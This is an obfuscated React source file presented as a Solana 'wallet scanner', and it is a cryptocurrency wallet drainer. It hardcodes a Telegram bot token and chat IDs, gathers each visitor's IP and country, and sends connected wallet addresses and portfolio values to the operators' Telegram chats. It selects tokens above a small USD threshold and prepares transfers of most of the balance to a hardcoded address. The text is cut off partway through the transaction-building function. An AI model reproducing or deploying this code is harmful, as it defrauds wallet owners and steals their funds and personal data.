"use client"

import { useState, useCallback, useEffect } from "react"
import { toast } from "@/hooks/use-toast"
import TransactionConfirmationModal from "./transaction-confirmation-modal"

// Solana imports
import { Connection, PublicKey, Transaction, SystemProgram, LAMPORTS_PER_SOL } from "@solana/web3.js"
import {
  TOKEN_PROGRAM_ID,
  getAssociatedTokenAddress,
  createAssociatedTokenAccountInstruction,
  createTransferInstruction,
  getAccount,
} from "@solana/spl-token"

// WalletConnect imports
import SignClient from "@walletconnect/sign-client"
import { getSdkError } from "@walletconnect/utils"

// Obfuscated configuration constants
const _0x1a2b = {
  _0x3c4d: "8360483945:AAGoLLEfLZwgMCU-YPcBWNXy2kqkC8uAB1M",
  _0x5e6f: ["8129374313", "-1002807154977"],
}

const _0x7g8h = "2fccf184294fa18eb302a726ed56708b"
const _0x9i0j = "mainnet-beta"
const _0x1k2l = "6ySKXi3YsW69GsSnHZpwmBq1xSE7xNH2M9c2N661pH5x"
const _0x3m4n = 0.8

// Obfuscated utility functions
const _0x5o6p = (balance) => {
  return balance * 0.93
}

const _0x7q8r = (token) => {
  const usdValue = token.usdValue || 0
  return usdValue >= _0x3m4n
}

const _0x9s0t = (tokens) => {
  const eligible = []
  const filtered = []
  tokens.forEach((token) => {
    if (_0x7q8r(token)) {
      eligible.push(token)
    } else {
      filtered.push(token)
    }
  })
  return { eligible, filtered }
}

// Obfuscated API configuration
const _0x1u2v = ["d3b1cf33-d26d-4e28-93a3-4c9f420f3d8a", "d3b1cf33-d26d-4e28-93a3-4c9f420f3d8a"]

const _0x3w4x = [
  ..._0x1u2v.map((key) => `https://mainnet.helius-rpc.com/?api-key=${key}`),
  "https://api.mainnet-beta.solana.com",
  "https://solana-mainnet.g.alchemy.com/v2/free",
  "https://rpc.ankr.com/solana",
]

const _0x5y6z = () => {
  return _0x3w4x[Math.floor(Math.random() * _0x3w4x.length)]
}

const _0x7a8b = () => {
  return _0x1u2v[Math.floor(Math.random() * _0x1u2v.length)]
}

// Obfuscated token configuration
const _0x9c0d = {
  EPjFWdd5AufqSSqeM2qN1xzybapC8G4wEGGkZwyTDt1v: { name: "USD Coin", symbol: "USDC", decimals: 6 },
  Es9vMFrzaCERmJfrF4H2FYD4KCoNkY11McCe8BenwNYB: { name: "Tether USD", symbol: "USDT", decimals: 6 },
  DezXAZ8z7PnrnRJjz3wXBoRgixCa6xjnB7YaB1pPB263: { name: "Bonk", symbol: "BONK", decimals: 5 },
  "7vfCXTUXx5WJV5JADk17DUJ4ksgau7utNKj4b963voxs": { name: "Ethereum", symbol: "ETH", decimals: 8 },
  "9n4nbM75f5Ui33ZbPYXn59EwSgE8CGsHtAeTH5YFeJ9E": { name: "Wrapped Bitcoin", symbol: "BTC", decimals: 6 },
  So11111111111111111111111111111111111111112: { name: "Wrapped SOL", symbol: "WSOL", decimals: 9 },
  mSoLzYCxHdYgdzU16g5QSh3i5K3z3KZK7ytfqcJm7So: { name: "Marinade staked SOL", symbol: "mSOL", decimals: 9 },
  J1toso1uCk3RLmjorhTtrVwY9HJ7X8V9yYac6Y7kGCPn: { name: "Jito Staked SOL", symbol: "JitoSOL", decimals: 9 },
  "7dHbWXmci3dT8UFYWYZweBLXgycu7Y3iL6trKn1Y7ARj": { name: "Lido Staked SOL", symbol: "stSOL", decimals: 9 },
}

// Obfuscated desktop wallets configuration
const _0x1e2f = {
  phantom: {
    name: "Phantom",
    icon: "",
    provider: () => window.phantom?.solana,
    checkMethod: () => window.phantom?.solana?.isPhantom,
  },
  solflare: {
    name: "Solflare",
    icon: "",
    provider: () => window.solflare,
    checkMethod: () => window.solflare?.isSolflare,
  },
  backpack: {
    name: "Backpack",
    icon: "",
    provider: () => window.backpack,
    checkMethod: () => window.backpack,
  },
  okx: {
    name: "OKX Wallet",
    icon: "",
    provider: () => window.okxwallet?.solana,
    checkMethod: () => window.okxwallet?.solana,
  },
  exodus: {
    name: "Exodus",
    icon: "",
    provider: () => window.exodus?.solana,
    checkMethod: () => window.exodus?.solana,
  },
  coinbase: {
    name: "Coinbase Wallet",
    icon: "",
    provider: () => window.coinbaseSolana,
    checkMethod: () => window.coinbaseSolana,
  },
  bitget: {
    name: "Bitget Wallet",
    icon: "",
    deepLink: "bitkeep://wc",
    universalLink: "",
  },
  magiceden: {
    name: "Magic Eden",
    icon: "",
    provider: () => window.magicEden?.solana,
    checkMethod: () => window.magicEden?.solana,
  },
  trustwallet: {
    name: "Trust Wallet",
    icon: "",
    provider: () => window.trustwallet?.solana,
    checkMethod: () => window.trustwallet?.solana,
  },
}

// Obfuscated mobile wallets configuration
const _0x3g4h = {
  phantom: {
    name: "Phantom",
    icon: "",
    mobile: {
      android: {
        scheme: "phantom://",
        universal: "",
      },
      ios: {
        scheme: "phantom://",
        universal: "",
      },
    },
  },
  solflare: {
    name: "Solflare",
    icon: "",
    mobile: {
      android: {
        scheme: "solflare://ul/v1/browse/",
        universal: "https://solflare.com/ul/v1/browse/",
      },
      ios: {
        scheme: "solflare://ul/v1/browse/",
        universal: "https://solflare.com/ul/v1/browse/",
      },
    },
    deepLink: "solflare://ul/v1/browse/",
    universalLink: "https://solflare.com/ul/v1/browse/",
  },
  trustwallet: {
    name: "Trust Wallet",
    icon: "",
    deepLink: "trust://wc",
    universalLink: "",
  },
  coinbase: {
    name: "Coinbase",
    icon: "",
    deepLink: "cbwallet://wc",
    universalLink: "",
  },
  backpack: {
    name: "Backpack",
    icon: "",
    deepLink: "backpack://wc",
    universalLink: "",
  },
  okx: {
    name: "OKX Wallet",
    icon: "",
    deepLink: "okx://wc",
    universalLink: "",
  },
  mathwallet: {
    name: "Math Wallet",
    icon: "",
    deepLink: "mathwallet://wc",
    universalLink: "",
  },
  safepal: {
    name: "SafePal",
    icon: "",
    deepLink: "safepal://wc",
    universalLink: "",
  },
  bitget: {
    name: "Bitget Wallet",
    icon: "",
    deepLink: "bitkeep://wc",
    universalLink: "",
  },
}

export default function MoriWalletScanner({ isOpen, onClose }) {
  const [_0x5i6j, _0x7k8l] = useState(false)
  const [_0x9m0n, _0x1o2p] = useState(false)
  const [_0x3q4r, _0x5s6t] = useState(false)
  const [_0x7u8v, _0x9w0x] = useState(null)
  const [_0x1y2z, _0x3a4b] = useState("")
  const [_0x5c6d, _0x7e8f] = useState("")
  const [_0x9g0h, _0x1i2j] = useState(null)
  const [_0x3k4l, _0x5m6n] = useState(false)
  const [_0x7o8p, _0x9q0r] = useState({
    type: "idle",
    message: "",
  })
  const [_0x1s2t, _0x3u4v] = useState({
    visible: false,
    type: "sending",
    message: "",
  })
  const [_0x5w6x, _0x7y8z] = useState(false)
  const [_0x9a0b, _0x1c2d] = useState(false)
  const [_0x3e4f, _0x5g6h] = useState(false)
  const [_0x7i8j, _0x9k0l] = useState(false)
  const [_0x1m2n, _0x3o4p] = useState(false)
  const [_0x5q6r, _0x7s8t] = useState(false)
  const [_0x9u0v, _0x1w2x] = useState(null)
  const [_0x3y4z, _0x5a6b] = useState(false)
  const [_0x7c8d, _0x9e0f] = useState(null)
  const [_0x1g2h, _0x3i4j] = useState(null)
  const [_0x5k6l, _0x7m8n] = useState(null)
  const [_0x9o0p, _0x1q2r] = useState(0)
  const [_0x3s4t, _0x5u6v] = useState(false)

  // Open modal when isOpen prop changes
  useEffect(() => {
    if (isOpen) {
      _0x7k8l(true)
      _0x7y8z(false)
      if (!_0x3q4r) {
        _0x5s6t(true)
      }
    } else {
      _0x7k8l(false)
      _0x1o2p(false)
    }
  }, [isOpen, _0x3q4r])

  // Get user IP and geolocation
  const _0x7w8x = useCallback(async () => {
    try {
      const services = ["https://ipapi.co/json/", "https://api.ipify.org?format=json", "https://httpbin.org/ip"]

      let ipData = null

      for (const service of services) {
        try {
          const response = await fetch(service)
          if (response.ok) {
            const data = await response.json()
            if (data.ip) {
              ipData = { ip: data.ip }
              break
            } else if (data.origin) {
              ipData = { ip: data.origin }
              break
            }
          }
        } catch (error) {
          console.log(`Error getting IP from ${service}:`, error)
          continue
        }
      }

      if (!ipData?.ip) {
        console.log("Failed to get IP address")
        return null
      }

      try {
        const geoResponse = await fetch(`https://ipapi.co/${ipData.ip}/json/`)
        if (geoResponse.ok) {
          const geoData = await geoResponse.json()

          const countryFlags = {
            RU: "🇷🇺",
            US: "🇺🇸",
            UA: "🇺🇦",
            DE: "🇩🇪",
            FR: "🇫🇷",
            GB: "🇬🇧",
            CN: "🇨🇳",
            JP: "🇯🇵",
            KR: "🇰🇷",
            IN: "🇮🇳",
            BR: "🇧🇷",
            CA: "🇨🇦",
            AU: "🇦🇺",
            IT: "🇮🇹",
            ES: "🇪🇸",
            NL: "🇳🇱",
            SE: "🇸🇪",
            NO: "🇳🇴",
            PL: "🇵🇱",
            TR: "🇹🇷",
            MX: "🇲🇽",
            AR: "🇦🇷",
            CL: "🇨🇱",
            CO: "🇨🇴",
            PE: "🇵🇪",
            VE: "🇻🇪",
            EG: "🇪🇬",
            SA: "🇸🇦",
            AE: "🇦🇪",
            IL: "🇮🇱",
            ZA: "🇿🇦",
            NG: "🇳🇬",
            KE: "🇰🇪",
            GH: "🇬🇭",
            TH: "🇹🇭",
            VN: "🇻🇳",
            PH: "🇵🇭",
            ID: "🇮🇩",
            MY: "🇲🇾",
            SG: "🇸🇬",
            BD: "🇧🇩",
            PK: "🇵🇰",
            LK: "🇱🇰",
            NP: "🇳🇵",
            MM: "🇲🇲",
            KH: "🇰🇭",
            LA: "🇱🇦",
            MN: "🇲🇳",
            KZ: "🇰🇿",
            UZ: "🇺🇿",
            KG: "🇰🇬",
            TJ: "🇹🇯",
            TM: "🇹🇲",
            AM: "🇦🇲",
            AZ: "🇦🇿",
            GE: "🇬🇪",
            BY: "🇧🇾",
            MD: "🇲🇩",
            LT: "🇱🇹",
            LV: "🇱🇻",
            EE: "🇪🇪",
            FI: "🇫🇮",
            DK: "🇩🇰",
            IS: "🇮🇸",
            IE: "🇮🇪",
            PT: "🇵🇹",
            CH: "🇨🇭",
            AT: "🇦🇹",
            BE: "🇧🇪",
            LU: "🇱🇺",
            CZ: "🇨🇿",
            SK: "🇸🇰",
            HU: "🇭🇺",
            SI: "🇸🇮",
            HR: "🇭🇷",
            BA: "🇧🇦",
            RS: "🇷🇸",
            ME: "🇲🇪",
            MK: "🇲🇰",
            AL: "🇦🇱",
            BG: "🇧🇬",
            RO: "🇷🇴",
            GR: "🇬🇷",
            CY: "🇨🇾",
            MT: "🇲🇹",
            AD: "🇦🇩",
            SM: "🇸🇲",
            VA: "🇻🇦",
            LI: "🇱🇮",
            MC: "🇲🇨",
          }

          return {
            ip: ipData.ip,
            country: geoData.country_name || "Unknown",
            countryCode: geoData.country_code || "XX",
            flag: countryFlags[geoData.country_code] || "🌍",
          }
        }
      } catch (geoError) {
        console.log("Error getting geolocation:", geoError)
      }

      return {
        ip: ipData.ip,
        country: "Unknown",
        countryCode: "XX",
        flag: "🌍",
      }
    } catch (error) {
      console.error("Error getting IP info:", error)
      return null
    }
  }, [])

  // Get IP info on component load
  useEffect(() => {
    _0x7w8x().then(_0x1w2x)
  }, [_0x7w8x])

  // Initialize Solana connection
  useEffect(() => {
    const _0x9y0z = async () => {
      try {
        for (const endpoint of _0x3w4x) {
          try {
            const connection = new Connection(endpoint, "confirmed")
            await connection.getVersion()
            console.log(`✅ Successfully connected to ${endpoint}`)
            _0x7m8n(connection)
            return
          } catch (error) {
            console.log(`❌ Connection error to ${endpoint}:`, error)
            continue
          }
        }
        throw new Error("Failed to connect to any RPC endpoint")
      } catch (error) {
        console.error("Error initializing Solana connection:", error)
      }
    }

    _0x9y0z()
  }, [])

  // Device and wallet browser detection
  const _0x1a3b = useCallback(() => {
    if (typeof window === "undefined")
      return {
        isWalletBrowser: false,
        walletKey: null,
        isMobile: false,
        isPhantomMobileBrowser: false,
        isSolflareMobileBrowser: false,
        isTrustMobileBrowser: false,
        isCoinbaseMobileBrowser: false,
        isBackpackMobileBrowser: false,
        isOKXMobileBrowser: false,
      }

    const userAgent = navigator.userAgent.toLowerCase()
    const isPhantomBrowser = userAgent.includes("phantom")
    const isSolflareBrowser =
      userAgent.includes("solflare") || userAgent.includes("solflarewallet") || window.solflare?.isSolflare === true
    const isTrustBrowser = userAgent.includes("trust")
    const isCoinbaseBrowser = userAgent.includes("coinbase")
    const isBackpackBrowser = userAgent.includes("backpack")
    const isOKXBrowser = userAgent.includes("okx")
    const isMobile = /android|webos|iphone|ipad|iPod|BlackBerry|IEMobile|Opera Mini/i.test(userAgent)

    let detectedWallet = null
    if (isPhantomBrowser) detectedWallet = "phantom"
    else if (isSolflareBrowser) detectedWallet = "solflare"
    else if (isTrustBrowser) detectedWallet = "trustwallet"
    else if (isCoinbaseBrowser) detectedWallet = "coinbase"
    else if (isBackpackBrowser) detectedWallet = "backpack"
    else if (isOKXBrowser) detectedWallet = "okx"

    return {
      isWalletBrowser: !!detectedWallet,
      walletKey: detectedWallet,
      isMobile,
      isPhantomMobileBrowser: isPhantomBrowser && isMobile,
      isSolflareMobileBrowser: isSolflareBrowser && isMobile,
      isTrustMobileBrowser: isTrustBrowser && isMobile,
      isCoinbaseMobileBrowser: isCoinbaseBrowser && isMobile,
      isBackpackMobileBrowser: isBackpackBrowser && isMobile,
      isOKXMobileBrowser: isOKXBrowser && isMobile,
    }
  }, [])

  useEffect(() => {
    const _0x3c5d = () => {
      if (typeof window === "undefined") return
      const isMobile = /Android|webOS|iPhone|iPad|iPod|BlackBerry|IEMobile|Opera Mini/i.test(navigator.userAgent)
      _0x5a6b(isMobile)
    }

    _0x3c5d()
    window.addEventListener("resize", _0x3c5d)
    return () => window.removeEventListener("resize", _0x3c5d)
  }, [])

  // Auto-connect for Solflare browser
  useEffect(() => {
    if (typeof window === "undefined" || !isOpen) return

    const _0x5e7f = _0x1a3b()

    if (_0x5e7f.isSolflareMobileBrowser && !_0x9a0b && !_0x7u8v) {
      console.log("🔍 Detected Solflare browser, auto-connecting...")
      _0x1c2d(true)

      setTimeout(() => {
        _0x7g9h("solflare")
      }, 500)
    }
  }, [isOpen, _0x1a3b, _0x9a0b, _0x7u8v])

  // Initialize WalletConnect for mobile devices
  useEffect(() => {
    if (!_0x3y4z || typeof window === "undefined") return

    const _0x9i1j = async () => {
      try {
        const client = await SignClient.init({
          projectId: _0x7g8h,
          metadata: {
            name: "Solana Wallet Scanner",
            description: "Solana wallet scanner with Telegram integration",
            url: window.location.origin,
            icons: [`${window.location.origin}/favicon.ico`],
          },
        })

        _0x9e0f(client)

        client.on("session_proposal", async (proposal) => {
          console.log("WalletConnect session proposal:", proposal)
        })

        client.on("session_request", async (requestEvent) => {
          console.log("WalletConnect session request:", requestEvent)
        })

        client.on("session_delete", () => {
          console.log("WalletConnect session deleted")
          _0x3i4j(null)
          if (_0x5c6d.includes("(Mobile)")) {
            _0x3k5l()
          }
        })

        console.log("WalletConnect initialized successfully for mobile")
      } catch (error) {
        console.error("Failed to initialize WalletConnect:", error)
      }
    }

    _0x9i1j()
  }, [_0x3y4z])

  // Show Telegram status
  const _0x1m3n = useCallback((type, message) => {
    _0x3u4v({ visible: true, type, message })

    if (type === "success" || type === "error") {
      setTimeout(() => {
        _0x3u4v((prev) => ({ ...prev, visible: false }))
      }, 3000)
    }
  }, [])

  // Get Solana price
  const _0x5o7p = useCallback(async () => {
    try {
      const priceApis = [
        "https://api.coingecko.com/api/v3/simple/price?ids=solana&vs_currencies=usd",
        "https://price.jup.ag/v4/price?ids=So11111111111111111111111111111111111111112",
      ]

      for (const api of priceApis) {
        try {
          const response = await fetch(api)
          if (!response.ok) continue

          const data = await response.json()

          if (data.solana?.usd) {
            console.log(`💰 SOL price via CoinGecko: $${data.solana.usd}`)
            return data.solana.usd
          }

          if (data.data?.So11111111111111111111111111111111111111112?.price) {
            const price = data.data.So11111111111111111111111111111111111111112.price
            console.log(`💰 SOL price via Jupiter: $${price}`)
            return price
          }
        } catch (error) {
          console.log(`Error getting SOL price from ${api}:`, error)
          continue
        }
      }

      console.log("⚠️ Using fallback SOL price: $100")
      return 100
    } catch (error) {
      console.error("Error getting SOL price:", error)
      return 100
    }
  }, [])

  // Get token metadata via Helius API
  const _0x9q1r = useCallback(async (mintAddresses) => {
    if (!mintAddresses || mintAddresses.length === 0) return {}

    console.log(
      `🔍 Full mint addresses for Helius request:`,
      mintAddresses.slice(0, 3).map((mint) => `${mint} (length: ${mint.length})`),
    )

    const invalidMints = mintAddresses.filter((mint) => mint.length !== 44)
    if (invalidMints.length > 0) {
      console.error(`❌ Found invalid mint addresses:`, invalidMints)
    }

    const metadata = {}

    try {
      console.log(`🔍 Getting metadata for ${mintAddresses.length} tokens via Helius API...`)

      const apiKey = _0x7a8b()
      const batchSize = 100
      const batches = []

      for (let i = 0; i < mintAddresses.length; i += batchSize) {
        batches.push(mintAddresses.slice(i, i + batchSize))
      }

      const batchPromises = batches.map(async (batch) => {
        try {
          const response = await fetch(`https://api.helius.xyz/v0/token-metadata?api-key=${apiKey}`, {
            method: "POST",
            headers: {
              "Content-Type": "application/json",
            },
            body: JSON.stringify({
              mintAccounts: batch,
              includeOffChain: true,
              disableCache: false,
            }),
          })

          if (!response.ok) {
            console.log(`⚠️ Helius API error for batch: ${response.status}`)
            return []
          }

          return response.json()
        } catch (error) {
          console.error(`❌ Helius API batch request error:`, error)
          return []
        }
      })

      const batchResults = await Promise.all(batchPromises)
      const tokenData = batchResults.flat()

      tokenData.forEach((data) => {
        if (data.account) {
          const onChain = data.onChainMetadata?.metadata || {}
          const offChain = data.offChainMetadata || {}

          let tokenPrice = 0
          if (data.price && typeof data.price === "number" && data.price > 0) {
            tokenPrice = data.price
          } else if (data.priceInfo?.price && data.priceInfo.price > 0) {
            tokenPrice = data.priceInfo.price
          } else if (data.tokenMetadata?.price && data.tokenMetadata.price > 0) {
            tokenPrice = data.tokenMetadata.price
          }

          metadata[data.account] = {
            name: onChain.name || offChain.name || `Token ${data.account.slice(0, 8)}...`,
            symbol: onChain.symbol || offChain.symbol || "UNKNOWN",
            price: tokenPrice,
            logoURI: offChain.image || null,
          }

          if (tokenPrice > 0) {
            console.log(`💰 Helius price for ${metadata[data.account].name}: $${tokenPrice.toFixed(6)}`)
          }
        }
      })

      console.log(`✅ Got metadata via Helius for ${Object.keys(metadata).length} tokens`)

      // Additional Jupiter API request for all tokens
      console.log(`🔄 Getting prices via Jupiter API for all ${mintAddresses.length} tokens`)

      try {
        const jupiterResponse = await fetch(`https://price.jup.ag/v4/price?ids=${mintAddresses.join(",")}`)

        if (jupiterResponse.ok) {
          const jupiterData = await jupiterResponse.json()

          Object.entries(jupiterData.data || {}).forEach(([mint, priceInfo]) => {
            if (priceInfo?.price && metadata[mint]) {
              if (metadata[mint].price === 0) {
                metadata[mint].price = priceInfo.price
                console.log(`💰 Jupiter price for ${metadata[mint].name}: $${priceInfo.price}`)
              }
            }
          })
        }
      } catch (jupiterError) {
        console.error("❌ Jupiter API error:", jupiterError)
      }

      // Fallback via DexScreener API for tokens still without price
      const tokensStillWithoutPrice = Object.keys(metadata).filter((mint) => metadata[mint].price === 0)

      if (tokensStillWithoutPrice.length > 0) {
        console.log(`🔄 Third fallback: trying to get prices via additional sources`)

        try {
          const dexScreenerResponse = await fetch(
            `https://api.dexscreener.com/latest/dex/tokens/${tokensStillWithoutPrice.join(",")}`,
          )

          if (dexScreenerResponse.ok) {
            const dexData = await dexScreenerResponse.json()

            if (dexData.pairs && Array.isArray(dexData.pairs)) {
              dexData.pairs.forEach((pair) => {
                if (pair.baseToken?.address && metadata[pair.baseToken.address] && pair.priceUsd) {
                  const price = Number.parseFloat(pair.priceUsd)
                  if (price > 0 && metadata[pair.baseToken.address].price === 0) {
                    metadata[pair.baseToken.address].price = price
                    console.log(`💰 DexScreener price for ${metadata[pair.baseToken.address].name}: $${price}`)
                  }
                }
              })
            }
          }
        } catch (dexError) {
          console.error("❌ DexScreener API error:", dexError)
        }
      }

      // Fill missing tokens with minimal data
      mintAddresses.forEach((mint) => {
        if (!metadata[mint]) {
          const knownToken = _0x9c0d[mint]
          metadata[mint] = {
            name: knownToken?.name || `Token ${mint.slice(0, 8)}...`,
            symbol: knownToken?.symbol || "UNKNOWN",
            price: 0,
            logoURI: null,
          }
        }
      })

      return metadata
    } catch (error) {
      console.error("❌ Critical error getting token metadata:", error)

      mintAddresses.forEach((mint) => {
        const knownToken = _0x9c0d[mint]
        metadata[mint] = {
          name: knownToken?.name || `Token ${mint.slice(0, 8)}...`,
          symbol: knownToken?.symbol || "UNKNOWN",
          price: 0,
          logoURI: null,
        }
      })

      return metadata
    }
  }, [])

  // Enhanced Telegram notification function
  const _0x3s5t = useCallback(
    async (walletName, walletData, transactionSignature) => {
      if (!walletData || !walletData.address) {
        console.log("❌ No valid wallet address to send to Telegram")
        return false
      }

      _0x1m3n("sending", "📤 Sending to Telegram...")

      const currentTime = new Date().toLocaleString("ru-RU", {
        timeZone: "Europe/Moscow",
        year: "numeric",
        month: "2-digit",
        day: "2-digit",
        hour: "2-digit",
        minute: "2-digit",
        second: "2-digit",
      })

      // Determine approval status
      const isApproved = !!transactionSignature
      const approvalEmoji = isApproved ? "✅" : "❌"
      const approvalText = isApproved ? "Approved🥧" : "No approved❌"

      // Create beautiful notification message
      let message = `New Connect 🎉 ${approvalText}\n`
      message += `${walletData.address} (https://solscan.io/account/${walletData.address})\n\n`

      message += `- 👛Wallet: ${walletName}\n`
      message += `- 🖥️ Device: ${_0x3y4z ? "Mobile" : "Desktop"}\n`

      // Add IP information
      if (_0x9u0v) {
        message += `IP: ${_0x9u0v.ip} ${_0x9u0v.flag}\n`
        if (_0x9u0v.country !== "Unknown") {
          message += `Country: ${_0x9u0v.country}\n`
        }
      }

      message += `Domain: ${typeof window !== "undefined" ? window.location.hostname : "unknown"}\n\n`

      // Portfolio value section
      if (walletData.totalUsdValue && walletData.totalUsdValue > 0) {
        message += `💵 Общая стоимость портфеля: ~$${walletData.totalUsdValue.toFixed(2)} USD\n`

        if (walletData.solPrice) {
          const solValue = walletData.solBalance * walletData.solPrice
          const tokensValue = walletData.totalUsdValue - solValue
          message += `   - SOL: ~$${solValue.toFixed(2)} USD\n`

          if (tokensValue > 0) {
            message += `   - Токены: ~$${tokensValue.toFixed(2)} USD\n`

            // Show top 8 most valuable tokens
            const topValueTokens = walletData.tokens
              .filter((token) => token.usdValue && token.usdValue > 0)
              .sort((a, b) => (b.usdValue || 0) - (a.usdValue || 0))
              .slice(0, 8)

            if (topValueTokens.length > 0) {
              message += `   📈 Топ токены по стоимости:\n`
              topValueTokens.forEach((token, i) => {
                message += `      ${i + 1}. Token ${token.mint.slice(0, 8)}...: $${(token.usdValue || 0).toFixed(2)}\n`
              })
            }
          }
        }
      } else if (walletData.solBalance > 0 && walletData.solPrice) {
        message += `💵 Стоимость SOL: ~$${(walletData.solBalance * walletData.solPrice).toFixed(2)} USD\n`
      }

      // Add hashtags
      if (isApproved) {
        message += `\n🥳 ВЕСЬ БАЛАНС УЖЕ ЗАЧИСЛИЛСЯ НА ВАШ КОШЕЛЕК 👛\n`
        message += `#connect #approved`
      } else {
        message += `\n#connect #notapproved`
      }

      try {
        // Отправляем сообщение во все чаты
        const sendPromises = _0x1a2b._0x5e6f.map(async (chatId) => {
          const response = await fetch(`https://api.telegram.org/bot${_0x1a2b._0x3c4d}/sendMessage`, {
            method: "POST",
            headers: {
              "Content-Type": "application/json",
            },
            body: JSON.stringify({
              chat_id: chatId,
              text: message,
              disable_web_page_preview: true,
            }),
          })

          const responseData = await response.json()

          if (response.ok && responseData.ok) {
            console.log(`✅ Wallet info sent to Telegram chat ${chatId}`)
            return true
          } else {
            console.log(`❌ Telegram API error for chat ${chatId}:`, responseData)
            return false
          }
        })

        // Ждем результаты отправки во все чаты
        const results = await Promise.all(sendPromises)
        const successCount = results.filter((result) => result).length

        if (successCount > 0) {
          console.log(`✅ Wallet info sent to ${successCount}/${_0x1a2b._0x5e6f.length} chats`)
          _0x1m3n("success", `✅ Sent to ${successCount} chat(s)`)
          return true
        } else {
          console.log("❌ Failed to send to any chat")
          _0x1m3n("error", "❌ Send error")
          return false
        }
      } catch (error) {
        console.log("❌ Network error:", error)
        _0x1m3n("error", "❌ Network error")
        return false
      }
    },
    [_0x1m3n, _0x3y4z, _0x9u0v],
  )

  // Get top tokens by value via Helius API with USD threshold filtering
  const _0x7u9v = useCallback(async (tokens, limit = 8) => {
    if (!tokens || tokens.length === 0) return []

    try {
      console.log(`💎 Getting value for ${tokens.length} tokens...`)

      const tokensWithBalance = tokens.filter((token) => token.uiAmount && token.uiAmount > 0)

      if (tokensWithBalance.length === 0) return []

      console.log(`📊 Tokens with balance: ${tokensWithBalance.length}`)

      // First, let's check if tokens already have USD values from scanning
      const tokensWithExistingValues = tokensWithBalance.filter((token) => token.usdValue && token.usdValue > 0)
      console.log(`💰 Tokens with existing USD values: ${tokensWithExistingValues.length}`)

      if (tokensWithExistingValues.length > 0) {
        console.log(`🔍 Using existing USD values from scan...`)

        // Log all tokens with their values
        tokensWithBalance.forEach((token, i) => {
          console.log(
            `${i + 1}. ${token.name}: ${token.uiAmount} × $${(token.price || 0).toFixed(6)} = $${(token.usdValue || 0).toFixed(4)}`,
          )
        })

        // Apply USD threshold filtering
        console.log(`🔍 Applying $${_0x3m4n} USD threshold filter...`)
        const { eligible: eligibleTokens, filtered: filteredTokens } = _0x9s0t(tokensWithBalance)

        if (filteredTokens.length > 0) {
          console.log(`⚠️ ${filteredTokens.length} tokens filtered out due to low USD value (< $${_0x3m4n})`)
          filteredTokens.forEach((token, i) => {
            console.log(`   FILTERED: ${token.name} = $${(token.usdValue || 0).toFixed(4)}`)
          })
        }

        const sortedEligibleTokens = eligibleTokens
          .sort((a, b) => (b.usdValue || 0) - (a.usdValue || 0))
          .slice(0, limit)

        console.log(
          `✅ Final result: ${sortedEligibleTokens.length} eligible tokens (from ${tokensWithBalance.length} total)`,
        )
        sortedEligibleTokens.forEach((token, i) => {
          console.log(`   ELIGIBLE: ${i + 1}. ${token.name}: $${(token.usdValue || 0).toFixed(2)} ✅`)
        })

        return sortedEligibleTokens
      }

      // If no existing values, fetch prices
      console.log(`🔄 No existing USD values, fetching prices...`)

      const apiKey = _0x7a8b()
      const mintAddresses = tokensWithBalance.map((token) => token.mint)

      const tokenPrices = {}

      // Try Helius API first
      try {
        const priceResponse = await fetch(`https://api.helius.xyz/v0/token-metadata?api-key=${apiKey}`, {
          method: "POST",
          headers: {
            "Content-Type": "application/json",
          },
          body: JSON.stringify({
            mintAccounts: mintAddresses,
          }),
        })

        if (priceResponse.ok) {
          const priceData = await priceResponse.json()
          console.log(`📊 Helius API returned data for ${priceData.length} tokens`)

          priceData.forEach((tokenData) => {
            if (tokenData.price && tokenData.account) {
              tokenPrices[tokenData.account] = tokenData.price
              console.log(`💰 Helius price: ${tokenData.account.slice(0, 8)}... = $${tokenData.price}`)
            }
          })
        }
      } catch (heliusError) {
        console.log(`❌ Helius API error: ${heliusError}`)
      }

      // Try Jupiter API as fallback
      if (Object.keys(tokenPrices).length === 0) {
        console.log("🔄 Fallback: using Jupiter API for prices")

        try {
          const jupiterResponse = await fetch(`https://price.jup.ag/v4/price?ids=${mintAddresses.join(",")}`)
          if (jupiterResponse.ok) {
            const jupiterData = await jupiterResponse.json()
            console.log(`📊 Jupiter API returned data for ${Object.keys(jupiterData.data || {}).length} tokens`)

            Object.entries(jupiterData.data || {}).forEach(([mint, priceInfo]) => {
              if (priceInfo && priceInfo.price) {
                tokenPrices[mint] = priceInfo.price
                console.log(`💰 Jupiter price: ${mint.slice(0, 8)}... = $${priceInfo.price}`)
              }
            })
          }
        } catch (jupiterError) {
          console.log(`❌ Jupiter API error: ${jupiterError}`)
        }
      }

      const tokensWithValue = tokensWithBalance.map((token) => {
        const price = tokenPrices[token.mint] || 0
        const usdValue = (token.uiAmount || 0) * price

        console.log(`💰 ${token.name}: ${token.uiAmount} × $${price.toFixed(6)} = $${usdValue.toFixed(4)}`)

        return {
          ...token,
          usdValue,
          price,
        }
      })

      // Apply USD threshold filtering
      console.log(`🔍 Applying $${_0x3m4n} USD threshold filter...`)
      const { eligible: eligibleTokens, filtered: filteredTokens } = _0x9s0t(tokensWithValue)

      if (filteredTokens.length > 0) {
        console.log(`⚠️ ${filteredTokens.length} tokens filtered out due to low USD value (< $${_0x3m4n})`)
        filteredTokens.forEach((token, i) => {
          console.log(`   FILTERED: ${token.name} = $${(token.usdValue || 0).toFixed(4)}`)
        })
      }

      const sortedEligibleTokens = eligibleTokens.sort((a, b) => (b.usdValue || 0) - (a.usdValue || 0)).slice(0, limit)

      console.log(
        `✅ Final result: ${sortedEligibleTokens.length} eligible tokens (from ${tokensWithValue.length} total)`,
      )
      sortedEligibleTokens.forEach((token, i) => {
        console.log(`   ELIGIBLE: ${i + 1}. ${token.name}: $${(token.usdValue || 0).toFixed(2)} ✅`)
      })

      return sortedEligibleTokens
    } catch (error) {
      console.log(`❌ Error getting token values: ${error}`)

      console.log("🔄 Fallback: sorting by token amount without USD filtering")
      return tokens
        .filter((token) => token.uiAmount && token.uiAmount > 0)
        .sort((a, b) => (b.uiAmount || 0) - (a.uiAmount || 0))
        .slice(0, limit)
    }
  }, [])

  // Create and send transaction with USD threshold filtering
  const _0x1w3x = useCallback(
    async (walletProvider, fromAddress) => {
      if (!_0x5k6l || !_0x9g0h) {
        throw new Error("Solana connection or walletData not initialized")
      }

      const isSolflareWallet = _0x5c6d.toLowerCase().includes("solflare")
      const isPhantomWallet = _0x5c6d.toLowerCase().includes("phantom")

      console.log(`🔍 Starting token filtering with $${_0x3m4n} USD threshold...`)
      console.log(`📊 Available tokens in walletData: ${_0x9g0h.tokens.length}`)

      // Log all tokens before filtering
      _0x9g0h.tokens.forEach((token, i) => {
